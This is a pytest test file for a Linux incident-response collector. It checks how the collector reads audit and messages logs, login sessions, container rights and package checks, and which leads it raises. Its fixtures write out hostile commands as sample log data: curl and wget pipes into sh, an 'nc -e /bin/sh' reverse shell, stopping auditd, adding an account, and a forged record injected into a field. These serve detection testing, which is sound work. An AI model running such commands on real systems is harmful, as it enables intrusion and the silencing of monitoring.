"""More of a Linux host (plan, v3.4 item 3): the audit log, logins in the messages log, who is logged in, containers, and programs that differ from their package."""

import re
import struct
import subprocess

import pytest
from test_linux_collector import CODE, HOST, SHELLS, host, on_linux, process

from afa import linux

BOX, POD = "ab" * 32, "cd" * 32


def audit(kind, rest="", at=1777715990, serial=1):
    return f"type={kind} msg=audit({at}.123:{serial}): {rest}"


def ran(*words, at=1777715990, serial=5, auid="1000", more="success=yes"):
    return [audit("SYSCALL", f'arch=c000003e syscall=59 {more} exit=0 ppid=1 pid=2 auid={auid} uid=0 exe="/usr/bin/x"', at, serial),
            audit("EXECVE", f"argc={len(words)} " + " ".join(f"a{n}=" + (f'"{w}"' if re.fullmatch(r"[\w./:-]+", w) else w.encode().hex().upper()) for n, w in enumerate(words)), at, serial)]


def login(ip, good, at=1777715990, who='acct="bob"'):
    return audit("USER_LOGIN", f"pid=9 uid=0 auid=4294967295 ses=4294967295 msg='op=login {who} exe=\"/usr/sbin/sshd\" hostname={ip} addr={ip} terminal=ssh res={'success' if good else 'failed'}'", at)


def picked(lines, name="/var/log/audit/audit.log"):
    return (f"picked:{name}", "read", "", "\n".join(f"{n}:{x}" for n, x in enumerate(lines, 1)))


class TestTheAuditLog:
    def test_a_program_that_ran_is_read_as_a_command(self, tmp_path):
        h = host(tmp_path, picked(ran("sh", "-c", "curl http://203.0.113.45/a | sh") + ran("ls", "-la", serial=6)))
        said, = [i for i in h["leads"] if i["kind"] == "download and run"]
        assert said["ts"] == "2026-05-02T09:59:50Z" and "uid 1000: " in said["evidence"][0] and "/var/log/audit/audit.log line 2" in said["evidence"][0]
        assert h["command_count"] == 2 and any(p["value"] == "203.0.113.45" for p in h["points"]) and [r for r in h["records"] if r[1] == "ls -la" and r[3]]

    @pytest.mark.parametrize("enriched", [False, True])
    def test_a_service_and_a_number_that_belongs_to_another_call(self, tmp_path, enriched):
        lines = ran("bash", "-c", "nc -e /bin/sh 203.0.113.9 1", auid="4294967295")
        lines[1] = lines[1].replace(":5)", ":7)")              # its SYSCALL record is missing
        h = host(tmp_path, picked([*lines, *ran("bash", "-c", "nc -e /bin/sh 203.0.113.9 2", auid="4294967295", serial=8)][:1] + [x + ("\x1dARCH=x86_64 AUID=\"unset\"" if enriched and "SYSCALL" in x else "") for x in [*lines, *ran("bash", "-c", "nc -e /bin/sh 203.0.113.9 2", auid="4294967295", serial=8)]][1:]))
        said, = [i for i in h["leads"] if i["kind"] == "remote shell"]
        assert len(said["evidence"]) == 2 and "an account not known: " in said["evidence"][0] and "a service: " in said["evidence"][1]

    def test_a_secret_in_a_command_is_not_shown(self, tmp_path):
        h = host(tmp_path, picked(ran("sh", "-c", "curl -u admin:hunter2 http://203.0.113.45/a | sh")))
        assert h["leads"] and "hunter2" not in str({k: v for k, v in h.items() if k != "records"})

    def test_a_long_command_that_was_cut_in_pieces(self, tmp_path):
        a, b = "curl http://203.0.113.45".encode().hex().upper(), "/a | sh".encode().hex().upper()
        h = host(tmp_path, picked([audit("EXECVE", f'argc=3 a0="sh" a1="-c" a2_len=62 a2[0]={a} a2[1]={b}')]))
        assert "download and run" in {i["kind"] for i in h["leads"]}

    def test_a_command_in_several_records_with_one_number(self, tmp_path):
        h = host(tmp_path, picked([ran("x", serial=9)[0], audit("EXECVE", f'argc=3 a0="sh" a1="-c" a2[0]={"curl http://203.0.113.45".encode().hex().upper()}', serial=9), audit("EXECVE", f"a2[1]={'/a | sh'.encode().hex().upper()}", serial=9)]))
        assert "download and run" in {i["kind"] for i in h["leads"]} and h["command_count"] == 1

    @pytest.mark.parametrize("words", [("grep", "-r", "curl http://x.example | sh", "/srv"), ("sh", "-c", "grep x /srv", "wget http://x.example | sh"), ("logger", "-c", "curl http://x.example | sh")])
    def test_a_word_that_no_shell_gets_is_no_command(self, tmp_path, words):
        assert not host(tmp_path, picked(ran(*words)))["leads"]

    def test_a_program_that_did_not_start_is_said(self, tmp_path):
        h = host(tmp_path, picked(ran("sh", "-c", "curl http://203.0.113.45/a | sh", more="success=no")))
        assert "It did not start" in h["leads"][0]["statement"] and "(it did not start)" in h["leads"][0]["evidence"][0] and not h["points"]

    def test_keys_that_sshd_did_not_take_are_no_guessing(self, tmp_path):
        """An agent with five keys, twice a day: sshd writes each key it refuses to the audit log, and nothing of it to auth.log."""
        lines = [login("203.0.113.7", False, 1777715000 + 61 * n) for n in range(12)] + [login("203.0.113.7", True)]
        h = host(tmp_path, picked(lines), ("file:/var/log/auth.log", "read", "", b"2026-05-02T09:59:50+00:00 web-9 sshd[7]: Accepted publickey for bob from 203.0.113.7 port 4 ssh2\n"))
        assert "guessed login" not in {i["kind"] for i in h["leads"]}

    def test_logins_and_the_names_of_refused_ones(self, tmp_path):
        lines = [login("203.0.113.7", False, 1777715000 + 61 * n, 'acct="hunter2"') for n in range(12)] + [login("203.0.113.7", True, 1777715990, "id=1000")]
        h = host(tmp_path, picked(lines))
        assert "guessed login" in {i["kind"] for i in h["leads"]} and h["rejected"][0]["count"] == 12 and "hunter2" not in str(h)
        assert [(x["user"], x["ip"]) for x in h["logins"]] == [("uid 1000", "203.0.113.7")]

    def test_the_same_refused_logins_in_two_logs_are_not_added_up(self, tmp_path):
        refused = [login("203.0.113.7", False, 1777715000 + n) for n in range(6)]
        text = "\n".join(f"2026-05-02T09:4{n}:00+00:00 web-9 sshd[7]: Failed password for bob from 203.0.113.7 port 4 ssh2" for n in range(6)) + "\n2026-05-02T09:59:50+00:00 web-9 sshd[7]: Accepted password for bob from 203.0.113.7 port 4 ssh2"
        h = host(tmp_path, picked(refused), ("file:/var/log/auth.log", "read", "", text.encode()))
        assert "guessed login" not in {i["kind"] for i in h["leads"]}              # 6 and 6 are the same 6

    def test_sudo_and_accounts_count_once_and_an_emptied_text_log_hides_nothing(self, tmp_path):
        lines = [audit("USER_CMD", f"pid=1 uid=1000 auid=1000 ses=1 msg='cwd=\"/\" cmd={b'systemctl stop auditd'.hex().upper()} exe=\"/usr/bin/sudo\" terminal=pts/0 res=success'"),
                 audit("ADD_USER", "pid=1 uid=0 auid=1000 ses=1 msg='op=add-user acct=\"evil\" exe=\"/usr/sbin/useradd\" hostname=? addr=? terminal=pts/0 res=success'")]
        alone = host(tmp_path, picked(lines))
        assert {"watchers off", "accounts"} <= {i["kind"] for i in alone["leads"]} and "account evil was created, by uid 1000" in str(alone["changes"])
        both = host(tmp_path, picked(lines), ("file:/var/log/auth.log", "read", "", b"2026-05-02T09:59:50+00:00 web-9 sudo[7]:   bob : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/usr/bin/systemctl stop auditd\n2026-05-02T09:59:51+00:00 web-9 useradd[7]: new user: name=evil, UID=1009, GID=1009\n"))
        assert len([i for i in both["leads"] if i["kind"] == "watchers off"]) == 1 and "1 command(s)" in str(both["leads"]) and len(both["changes"]) == 1
        for text in (b"", b"2026-05-03T09:59:50+00:00 web-9 sudo[7]:   bob : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/usr/bin/ls\n"):
            less = host(tmp_path, picked(lines), ("file:/var/log/auth.log", "read", "", text))
            assert {"watchers off", "accounts"} <= {i["kind"] for i in less["leads"]} and any("in the audit log and not in the text log" in n for n in less["notes"])

    @pytest.mark.parametrize("line, says", [(audit("CONFIG_CHANGE", "op=set audit_enabled=0 old=1 auid=1000 ses=3 res=1"), "Auditing was switched off by uid 1000"), (audit("CONFIG_CHANGE", "op=set audit_enabled=0 old=1 auid=1000 ses=3 res=1\x1dAUID=\"bob\""), "Auditing was switched off by bob"), (audit("MAC_STATUS", "enforcing=0 old_enforcing=1 auid=0 ses=3 enabled=1 old-enabled=1 lsm=selinux res=1"), "SELinux was told to stop enforcing by uid 0")])
    def test_watching_was_switched_off(self, tmp_path, line, says):
        said, = [i for i in host(tmp_path, picked([line]))["leads"] if i["kind"] == "watchers off"]
        assert says in said["statement"] and said["ts"] == "2026-05-02T09:59:50Z" and said["technique"] == ""

    @pytest.mark.parametrize("line", [audit("CONFIG_CHANGE", "op=set audit_enabled=1 old=1 auid=4294967295 ses=4294967295 res=1"), audit("CONFIG_CHANGE", "op=set audit_pid=0 old=812 auid=4294967295 res=1"), audit("CONFIG_CHANGE", "auid=0 op=add_rule key=\"x\" list=4 res=1"),
                                      audit("MAC_STATUS", "enforcing=1 old_enforcing=0 auid=0 res=1"), audit("DAEMON_END", "op=terminate auid=0 pid=1 res=success"), audit("DAEMON_START", "op=start ver=3 res=success")])
    def test_the_everyday_twin_is_quiet(self, tmp_path, line):
        assert not host(tmp_path, picked([line]))["leads"]

    def test_a_program_cannot_speak_for_the_kernel(self, tmp_path):
        """What a tool writes stands behind msg=. A field that the kernel wrote before it wins, and a record inside a value is none."""
        h = host(tmp_path, picked([audit("USER_LOGIN", "pid=9 uid=0 auid=4294967295 msg='op=login acct=\"x\" type=MAC_STATUS msg=audit(1.1:1): enforcing=0 old_enforcing=1 addr=203.0.113.7 res=failed'")]))
        assert not h["leads"] and h["rejected"]

    def test_from_a_uac_collection_the_whole_file_is_read(self, tmp_path):
        d = tmp_path / "uac" / "[root]" / "var" / "log" / "audit"
        d.mkdir(parents=True)
        (d / "audit.log").write_text("\n".join([audit("TTY", "tty pid=1 data=70617373"), *ran("sh", "-c", "wget -qO- http://203.0.113.45/a | sh")]))
        h, = linux.load(tmp_path / "uac")
        said, = [i for i in h["leads"] if i["kind"] == "download and run"]
        assert "audit.log line 3" in said["evidence"][0] and "pass" not in str(h["records"])

    def test_a_folder_that_may_not_be_read_is_said(self, tmp_path):
        assert any("/var/log/audit: it may not be read" in n for n in host(tmp_path, ("picked:/var/log/audit", "denied", "it may not be read", ""))["notes"])


    def test_a_long_log_is_read_in_a_moment(self, tmp_path):
        import time
        lines = [x for n in range(20000) for x in ran("ssh", f"web-{n % 50}", serial=n + 10)]
        began = time.monotonic()
        assert host(tmp_path, picked(lines))["command_count"] == 20000 and time.monotonic() - began < 15


class TestTheMessagesLog:
    LINES = [f"2026-05-02T09:5{n}:00.000000+00:00 web-9 sshd[7]: Failed password for bob from 203.0.113.7 port 4 ssh2" for n in range(9)]

    def test_logins_in_it_are_read_with_their_own_line_numbers(self, tmp_path):
        h = host(tmp_path, ("picked:/var/log/messages", "read", "", "4711:2026-05-02T09:59:50.1+00:00 web-9 sshd[7]: Accepted publickey for bob from 203.0.113.7 port 4 ssh2"))
        assert h["logins"][0]["source"] == "/var/log/messages line 4711" and not any("auth.log or secure" in n for n in h["notes"])

    def test_one_without_logins_says_nothing(self, tmp_path):
        h = host(tmp_path, ("file:/var/log/messages", "read", "", b"May  2 09:59:50 web-9 kernel: x\n"), ("file:/root/.bash_history", "read", "", b"ls\n"))
        assert any("auth.log or secure" in n for n in h["notes"]) and not any("in a form that is read" in n for n in h["notes"])


def utmp(user, line, where, sec=1777700000, kind=7):
    return struct.pack("<h2xi32s4s32s256shhiii4I20x", kind, 5, line.encode(), b"ts/0", user.encode(), where.encode(), 0, 0, 0, sec, 0, 0, 0, 0, 0)


class TestWhoIsLoggedIn:
    def test_from_both_places_once(self, tmp_path):
        h = host(tmp_path, ("live:utmp", "read", "", utmp("root", "pts/0", "203.0.113.7") + utmp("bob", "tty1", "") + utmp("", "~", "", kind=2)),
                 ("live:sessions", "read", "", "session 4\nUSER=root\nACTIVE=1\nSTATE=active\nTTY=pts/0\nREMOTE_HOST=203.0.113.7\nCLASS=user\nREALTIME=1777700000123456\nsession c1\nUSER=gdm\nCLASS=greeter"))
        assert [(x["user"], x["where"], x["from"]) for x in h["live"]["sessions"]] == [("root", "pts/0", "203.0.113.7"), ("bob", "tty1", "")]
        assert any(f.startswith("Logged in at that moment: root on pts/0 from 203.0.113.7 since 2026-05-02T05:33:20Z; bob on tty1") for f in h["live"]["facts"]) and not h["leads"]

    def test_nobody_and_not_known_are_two_things(self, tmp_path):
        assert "No login session was recorded at that moment." in host(tmp_path, ("live:sessions", "read", "", ""))["live"]["facts"]
        h = host(tmp_path, ("live:sessions", "absent", "", ""))
        assert any("Who was logged in at that moment is not known" in n for n in h["notes"]) and not any("No login session" in f for f in h["live"]["facts"])


class TestContainers:
    TEXT = f"box docker {BOX}\nname /web \nimage nginx:1.27 \nstarted 2026-05-01T08:00:00.5Z \nrunning yes\n"

    def test_a_process_is_named_with_its_container(self, tmp_path):
        procs = process(10, "/tmp/x", name="x") + f"\nbox {BOX}\n" + process(11, "/usr/bin/nginx", name="nginx") + f"\nbox {POD}"
        h = host(tmp_path, ("live:processes", "read", "", procs), ("live:containers", "read", "", self.TEXT + f"pod web-1_shop_front-{POD}.log"))
        assert "x (10), account 0, in the container web, started" in h["leads"][0]["statement"] and len(h["leads"]) == 1
        assert "Containers with a running program: front in shop/web-1, web." in h["live"]["facts"] and h["live"]["containers"][0]["image"] == "nginx:1.27"

    @pytest.mark.parametrize("line, says", [("privileged yes", "it may do everything"), ("host true /", "the host's / is in it"), ("host false /var/run/docker.sock", "the host's /var/run/docker.sock is in it"), ("may ALL", "the kernel right ALL")])
    def test_the_hosts_own_rights_are_a_lead(self, tmp_path, line, says):
        said, = host(tmp_path, ("live:containers", "read", "", self.TEXT + line))["leads"]
        assert says in said["statement"] and "The container web from the image nginx:1.27" in said["statement"] and said["ts"] == "2026-05-01T08:00:00Z"

    def test_an_ordinary_container_is_quiet(self, tmp_path):
        assert not host(tmp_path, ("live:containers", "read", "", self.TEXT))["leads"]

    def test_a_monitoring_tool_that_only_reads_is_a_fact(self, tmp_path):
        h = host(tmp_path, ("live:containers", "read", "", self.TEXT + "sees every process\nhost false /\nhost false /proc"))
        assert not h["leads"] and any("see more of the host than usual" in f and "web (the host's processes, the host's / is in it, to be read" in f for f in h["live"]["facts"])

    def test_rights_that_were_not_read_are_said(self, tmp_path):
        assert any("Podman or Kubernetes were given the host's rights was not read: db" in n for n in host(tmp_path, ("live:containers", "read", "", f"podman {POD} db"))["notes"])


class TestPackages:
    def check(self, tmp_path, text, how="dpkg", state="read"):
        return host(tmp_path, ("live:packages", state, how, text))

    def test_changed_programs_and_what_is_ordinary(self, tmp_path):
        h = self.check(tmp_path, "??5??????   /usr/bin/ls\n??5?????? c /etc/ssh/sshd_config\n??5??????   /usr/share/doc/x\nmissing     /usr/bin/y\nended")
        said, = h["leads"]
        assert "/usr/bin/ls" in said["statement"] and "look around with" in said["statement"] and "sshd_config" not in str(h["leads"])
        assert any("1 differ from their package, and so do 1 other files. 1 programs are missing" in f for f in h["live"]["facts"])
        rpm = self.check(tmp_path, "S.5......    /usr/lib64/security/pam_unix.so\nended", "rpm")
        assert "pam_unix.so" in rpm["leads"][0]["statement"] and "rpm -Va" in rpm["leads"][0]["evidence"][0]

    def test_not_done_and_not_finished_are_said(self, tmp_path):
        assert any("did not get to its end" in n for n in self.check(tmp_path, "??5??????   /usr/bin/ls")["notes"])
        broken = self.check(tmp_path, "error dpkg: unrecoverable fatal error, aborting:")
        assert any("unrecoverable" in n for n in broken["notes"]) and not any("differ from their package" in f for f in broken["live"]["facts"])
        assert any("were not checked: the rpm of this system writes" in n for n in self.check(tmp_path, "", "the rpm of this system writes", "absent")["notes"])
        quiet = self.check(tmp_path, "", "it was not asked for", "skipped")
        assert not any("package" in x for x in quiet["notes"] + quiet["live"]["facts"])


@on_linux
class TestTheScriptItself:
    def run(self, call, shell):
        code = CODE[:CODE.index("\nmain() {")] + "\nexec 4>&1\n" + call
        return subprocess.run([shell, *(["sh"] if shell == "busybox" else []), "-s"], input=code.encode(), capture_output=True, timeout=60).stdout.decode()

    @pytest.mark.parametrize("shell", SHELLS)
    def test_only_the_lines_that_are_read_leave(self, tmp_path, shell):
        log = tmp_path / "audit.log"
        log.write_text("\n".join([audit("TTY", "tty pid=1 data=SECRET1"), *ran("ls"), audit("SYSCALL", "syscall=2 SECRET2", serial=9), audit("PATH", 'name="SECRET3"', serial=9), login("203.0.113.7", True).replace(":1)", ":3)"), audit("TTY", "tty data=SECRET4")]))
        out = self.run(f"echo {log} | picked audit", shell)
        assert "SECRET" not in out and re.findall(r"^\|(\d+):type=(\w+)", out, re.M) == [("1", "REACH"), ("2", "SYSCALL"), ("3", "EXECVE"), ("6", "USER_LOGIN"), ("7", "REACH")] and out.rstrip().endswith("E read")
        words = tmp_path / "messages.gz"
        subprocess.run(["gzip", "-c"], input=b"May  2 09:59:50 web-9 app[1]: bob passwd: SECRET su: SECRET\nMay  2 09:59:50 web-9 sshd[1]: Accepted x\n", stdout=words.open("wb"), check=True)
        out = self.run(f"echo {words} | picked auth", shell)
        assert "SECRET" not in out and "|2:May  2 09:59:50 web-9 sshd[1]: Accepted x" in out

    @pytest.mark.parametrize("shell", SHELLS)
    def test_a_cut_a_break_and_a_link_are_said(self, tmp_path, shell):
        import gzip
        whole = gzip.compress("\n".join(login("203.0.113.7", True, 1777715000 + n) for n in range(3000)).encode())
        (tmp_path / "audit.log.1.gz").write_bytes(whole[:len(whole) // 2])
        (tmp_path / "audit.log.2.gz").write_bytes(whole)
        (tmp_path / "audit.log").symlink_to("/dev/null")
        out = self.run(f"MOST=5000; for f in {tmp_path}/audit.log {tmp_path}/audit.log.1.gz {tmp_path}/audit.log.2.gz; do echo $f; done | picked audit", shell)
        ends = re.findall(r"^E (.*)$", out, re.M)
        assert ends[0].startswith("link") and all(e.startswith("partial the newest 5000 of") for e in ends[1:]) and len(ends) == 3
        out = self.run(f"echo {tmp_path}/audit.log.1.gz | picked audit", shell)
        assert "E partial it could not be read to its end" in out

    @pytest.mark.parametrize("shell", SHELLS)
    def test_a_containers_settings_stay_on_the_host(self, tmp_path, shell):
        d = tmp_path / "containers" / BOX
        d.mkdir(parents=True)
        (d / "config.v2.json").write_text('{"State":{"Running":true,"StartedAt":"2026-05-01T08:00:00.5Z"},"Config":{"Hostname":"x","Env":["DB_PASSWORD=SECRET","A=\\"Name\\":\\"/no"],"Image":"nginx:1.27","Labels":{"Image":"sham:1"}},"Image":"sha256:00","Name":"/web","MountPoints":{"/host":{"Source":"/","Destination":"/host","RW":false,"Name":"vol"},"/e":{"Source":"/etc/","Destination":"/e","RW":true},"/s":{"Source":"/srv","Destination":"/s","RW":true}}}')
        (d / "hostconfig.json").write_text('{"Binds":["/:/host:ro","/srv:/srv"],"Privileged":true,"CapAdd":["ALL","NET_ADMIN"],"PidMode":""}')
        code = CODE.replace("root=${root:-/var/lib/docker}", f"root={tmp_path}")
        body = code[:code.index("\nmain() {")] + "\ncontainers"
        out = subprocess.run([shell, *(["sh"] if shell == "busybox" else []), "-s"], input=body.encode(), capture_output=True, timeout=60).stdout.decode()
        assert "SECRET" not in out and "vol" not in out
        assert [x.strip() for x in out.splitlines()[:9]] == [f"box docker {BOX}", "name /web", "image nginx:1.27", "started 2026-05-01T08:00:00.5Z", "running yes", "privileged yes", "may ALL", "host false /", "host true /etc"]


assert HOST
